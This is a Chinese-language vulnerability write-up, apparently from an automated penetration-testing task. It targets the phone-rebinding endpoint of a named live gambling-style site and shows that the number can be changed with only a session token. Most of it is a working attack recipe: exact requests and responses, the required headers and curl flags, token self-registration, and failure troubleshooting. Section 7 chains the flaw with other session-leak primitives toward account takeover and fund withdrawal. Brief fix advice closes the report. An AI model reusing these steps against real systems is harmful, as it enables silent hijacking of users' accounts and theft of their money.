# /wps/member/info/mobile 改绑手机号无二次验证（静默改绑 → 账号接管直通步骤）

## 一、一句话结论
TCG /wps 会员网关的改绑手机号接口只校验「有会话」，不校验「是本人操作」：
无短信 OTP、无资金密码、无极验/滑块，持任意有效裸 token 的 `POST /wps/member/info/mobile` 即可把
会话本人账号的手机号改成任意未被占用的号码，返回 `200 {"success":true}` 并 **立即写库生效**（非待审核）。

## 二、前置条件
1. 任一有效会员会话的**裸** token（`Authorization: <token>`，不加 `Bearer`）。
   - 本站可现场自建：`GET /wps/session/key/rsa?t=<毫秒>` 取当轮模数 → `PUT /wps/member/register/mobile` → `POST /wps/session/login` 取 `value.token`。
2. 请求头族固定：`Merchant: <租户标识>`、`Device: web`、`Language: CN`、`Content-Type: application/json`。
3. 目标手机号未被其它账号占用（否则回 #1122）。
4. 该账号距上次改绑已过冷却期（否则回 #1353）。
5. 直连目标：`curl --noproxy '*' -4 -k`，单线程，间隔 ≥1.3s。

## 三、前端静态契约（证明调用链本身就没有 OTP 参数）
前端 `mc.js`：
- 常量表 `personalInfo = { setPersonalInfo: "/wps/member/info", setPersonalInfoMobile: "/wps/member/info/mobile", setNickName: "/wps/member/info/nickname" }`
- `infoMobile: e => http.post(personalInfo.setPersonalInfoMobile, { data: trimPersonalInfoData(e.data) })`

⇒ 请求体仅做 `trim` 后直投，**不含** `smsCode / otp / verifyCode / geetest` 任何字段。
后端的入参契约也照此实现，故不存在「前端漏传但后端强制」的可能（实测同样不需要）。

## 四、复现步骤

### A. 基线（记录改绑前的 mobile，用于前后比对）
```
GET /wps/member/info HTTP/2
Host: <TARGET>
Merchant: <MERCHANT>
Device: web
Language: CN
Authorization: <TOKEN>

→ HTTP/2 200, 1391B
{"success":true,"value":{"id":<CID>,"account":"...","nickname":"...","mobile":"5889****", ... }}
```
注意：该响应体会**明文回吐 `value.token`** —— 会话一旦泄露，此端点本身又是二次扩散点。

### B. 改绑（不带任何二次验证字段）
```
POST /wps/member/info/mobile HTTP/2
Host: <TARGET>
Merchant: <MERCHANT>
Device: web
Language: CN
Content-Type: application/json
Authorization: <TOKEN>

{"mobile":"<NEW_MOBILE>"}
```
```
← HTTP/2 200, 16B
x-module-id: PERSMOBILE3
{"success":true}
```
判据：`200` + `{"success":true}` + `x-module-id: PERSMOBILE3`，且 **无** `x-error-code`。

### C. 回读复核（成立与否的唯一硬判据）
```
GET /wps/member/info   （同 token，同头族）

→ HTTP/2 200, 1391B
{"success":true,"value":{"id":<CID>,"mobile":"5887****", ...}}
```
`mobile` 由改绑前的 `5889****` 变为 `5887****` ⇒ **改绑即时生效，不是待审核/占位**。

### D. 旁证一：唯一性校验先于任何验证（服务端确实受理了号码）
```
POST /wps/member/info/mobile
{"mobile":"<已被占用的号码>","customerId":<他人/其他自有账号 CID>}
```
```
← HTTP/2 400, 151B
x-error-code: customer_mobile_no_duplicated
{"success":false,"errorCode":"customer_mobile_no_duplicated",
 "message":"已有账号使用此手机号码。请使用其他手机号。 (#1122-xxxx)"}
```
⇒ 服务端已拿目标号码查库做唯一性比对，**全程未索要任何短信/OTP**；
挡住它的只是「号已被占用」这条业务规则，而不是身份校验。

### E. 旁证二：冷却维度是会话本人，反证写动作落点
紧接 B 再发一次（换成另一个未占用号码，body 里塞别人的 customerId）：
```
← HTTP/2 400, 162B
x-error-code: customer_update_cold_time_not_expired
{"success":false,"errorCode":"customer_update_cold_time_not_expired",
 "message":"资料处理中，目前暂无法再次修改，请稍后再试。 (#1353-xxxx)"}
```
⇒ 冷却由 B 刚改过而触发，与 `body.customerId` 无关 ⇒ 写动作落点就是会话本人。

## 五、判据汇总（三态）
| 现象 | 结论 |
|---|---|
| 200 `{"success":true}` + 回读 mobile 已变 | **成立**（无二次验证改绑原语） |
| 400 `customer_mobile_no_duplicated` (#1122) | 已受理号码、已查库，仅号码被占用 —— 仍算「无验证」，换号重试 |
| 400 `customer_update_cold_time_not_expired` (#1353) | 冷却期内，等冷却或用新账号 |
| 400/401 含 verify/sms/otp/verifyCode 族错误码 | **不成立**（该租户开了二次验证） |
| 200 但回读 mobile 未变 | **不成立**（假成功/异步待审） |

## 六、失败时的常见原因
1. token 加了 `Bearer ` 前缀 → 401（本站只认裸值）。
2. 缺 `Merchant` 头 → 租户路由失败，落 4xx/404。
3. 目标号已被占用 → #1122，换一个未占用号码。
4. 账号刚改过 → #1353，需等冷却（本次实测冷却为账号维度，非号码维度）。
5. 走系统代理 → 响应被改写/TLS EOF，务必 `--noproxy '*' -4`。
6. 只看到 200 就下结论 → 必须回读 `/wps/member/info` 比对 `mobile`，200 可能是空操作。

## 七、影响链（为什么这条值钱）
```
拿会话（本站已有多种形态的会话获取原语：/lgw/sessions 零凭据 GET 回吐完整会话含 token、
/wps/relay 尾斜杠零凭据穿透等，另 GET /wps/member/info 自身明文回吐 value.token）
   → 无二次验证改绑手机号（本条目，即时生效）
   → 受害者原号失联且无任何通知
   → 走「手机号 + OTP 重置密码」
   → 账号接管 → 提现/资金下发链路
```
单看本接口是 medium（前置为「已持有效会话」，且「旧号是否仍可登录 / 新号能否直接重置密码」两步本轮未实测，
故不主张已完成接管）；但在组合链里它是**唯一缺口的最后一环**。

## 八、修复建议
1. 改绑手机号必须双因子：向**旧号码**发 OTP 或校验登录密码/资金密码 + 向**新号码**发 OTP，双端确认后才落库。
2. 关键资料变更强制冷静期 + 站内信/短信/邮件三通道通知（本次改绑零通知）。
3. 响应体禁止回吐 `value.token` 等会话凭据。
4. 唯一性校验错误码（#1122）应在身份校验之后才返回，避免被当作号码存活 oracle。

## 九、溯源
- 任务：task#133 资金下发链路验证定向（主站锁定 https://www.78hk.top/）
- finding_id: 727（verdict=verified / status=confirmed）
- 时间：2026-11-09 13:04~13:18 UTC；Linux 跳板，python3 + curl（`--noproxy '*' -4 -k`，单线程 ≥1.3s）
- 工件：`/root/artex/data/tasks/133/i35624/`（`s6.py` / `s7.py` + `p6_*.body|.hdr` / `p7a_*.body|.hdr` / `p7b_*.body|.hdr` / `results.jsonl`），可逐字节复核
- 账号为现场自建，无他人数据